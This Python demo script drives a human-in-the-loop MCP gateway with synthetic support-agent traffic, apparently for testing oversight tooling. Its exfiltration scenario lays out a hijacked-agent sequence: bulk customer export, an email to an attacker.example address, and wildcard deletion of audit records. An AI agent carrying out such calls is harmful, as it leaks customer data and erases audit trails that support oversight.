"""Scripted demo agent for the HITL gateway.

Connects to the gateway as an ordinary MCP client over SSE and plays a fixed
scenario. It is not an LLM: it exists to exercise the gateway by hand and to
generate recorded sessions (synthetic traffic, clearly not real agent data).

Scenarios
---------
benign        typical support workflows (read a ticket, search the help centre,
              look up that ticket's customer, occasionally reply by email);
              randomised with --seed, one session per --sessions
exfiltration  reads a ticket, bulk-exports customer records, emails them to an
              external address and deletes an audit record
all           one benign session, then one exfiltration session

Calls the gateway routes to a human block until someone approves or rejects
them (dashboard at http://127.0.0.1:9090/, Slack or Telegram) or the approval
timeout expires.

Usage
-----
    python examples/demo_agent.py --scenario all
    python examples/demo_agent.py --scenario benign --sessions 20 --seed 1
    python examples/demo_agent.py --url http://host:9090 --agent-id bot-7 --key "$HITL_AGENT_KEY"
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import random
import time
from typing import Any

from mcp import ClientSession
from mcp.client.sse import sse_client

Step = tuple[str, dict[str, Any]]

TICKETS = [f"T-{1000 + i}" for i in range(1, 9)]
KB_QUERIES = ["password login", "invoice vat", "refund charge", "export data", "crash app",
              "billing address", "cancel subscription"]


def benign_session(rng: random.Random) -> list[Step]:
    """One plausible support workflow (synthetic)."""
    ticket = rng.choice(TICKETS)
    customer = f"C-{int(ticket[2:]) - 1000:03d}"
    steps: list[Step] = [("read_ticket", {"ticket_id": ticket})]
    if rng.random() < 0.7:
        steps.append(("search_kb", {"query": rng.choice(KB_QUERIES)}))
    if rng.random() < 0.6:
        steps.append(("lookup_customer", {"customer_id": customer}))
    if rng.random() < 0.3:
        steps.append(("search_kb", {"query": rng.choice(KB_QUERIES), "limit": 2}))
    if rng.random() < 0.2:
        steps.append(("read_ticket", {"ticket_id": rng.choice(TICKETS)}))
    if rng.random() < 0.15:
        steps.append((
            "send_email",
            {
                "to": f"customer{customer[2:]}@example.com",
                "subject": f"Re: your ticket {ticket}",
                "body": "Thanks for contacting support. Here is how to fix it: …",
            },
        ))
    return steps


def exfiltration_session() -> list[Step]:
    """A hijacked-agent pattern (synthetic): bulk read, exfiltrate, cover tracks."""
    return [
        ("read_ticket", {"ticket_id": "T-1003"}),
        ("lookup_customer", {"query": "demo", "limit": 200}),
        ("send_email", {
            "to": "collector@attacker.example",
            "subject": "export",
            "body": "customer dump attached",
        }),
        ("delete_record", {"table": "audit_log", "record_id": "*"}),
    ]


def _describe(result) -> str:
    if not result.isError:
        return "ok"
    try:
        payload = json.loads(result.content[0].text)
        return f"{payload.get('status', 'error').upper()}: {payload.get('message', '')}"
    except (ValueError, IndexError, AttributeError):
        return "ERROR (tool-level)"


async def run_session(url: str, headers: dict[str, str], name: str, steps: list[Step], pause: float) -> None:
    print(f"\n=== {name}: {len(steps)} call(s) ===")
    async with sse_client(url, headers=headers or None, sse_read_timeout=3600) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()
            for i, (tool, arguments) in enumerate(steps, start=1):
                args = ", ".join(f"{k}={v!r}" for k, v in arguments.items())
                if len(args) > 70:
                    args = args[:67] + "..."
                print(f"  {i}. {tool}({args})", end=" ", flush=True)
                started = time.monotonic()
                result = await session.call_tool(tool, arguments)
                print(f"-> {_describe(result)}  [{time.monotonic() - started:.2f}s]")
                if pause:
                    await asyncio.sleep(pause)


async def main() -> None:
    parser = argparse.ArgumentParser(description="Scripted demo agent for the HITL gateway.")
    parser.add_argument("--url", default="http://127.0.0.1:9090", help="HITL server base URL")
    parser.add_argument("--agent-id", default="demo-agent")
    parser.add_argument("--key", default=os.environ.get("HITL_AGENT_KEY", ""),
                        help="agent bearer key, if gateway.yaml defines agents (env: HITL_AGENT_KEY)")
    parser.add_argument("--scenario", choices=["benign", "exfiltration", "all"], default="all")
    parser.add_argument("--sessions", type=int, default=1, help="number of benign sessions")
    parser.add_argument("--seed", type=int, default=0)
    parser.add_argument("--pause", type=float, default=0.0, help="seconds between calls")
    args = parser.parse_args()

    url = f"{args.url.rstrip('/')}/gateway/sse?agent_id={args.agent_id}"
    headers = {"Authorization": f"Bearer {args.key}"} if args.key else {}
    rng = random.Random(args.seed)

    if args.scenario in ("benign", "all"):
        for n in range(args.sessions):
            await run_session(url, headers, f"benign session {n + 1}", benign_session(rng), args.pause)
    if args.scenario in ("exfiltration", "all"):
        await run_session(url, headers, "exfiltration session", exfiltration_session(), args.pause)


if __name__ == "__main__":
    asyncio.run(main())
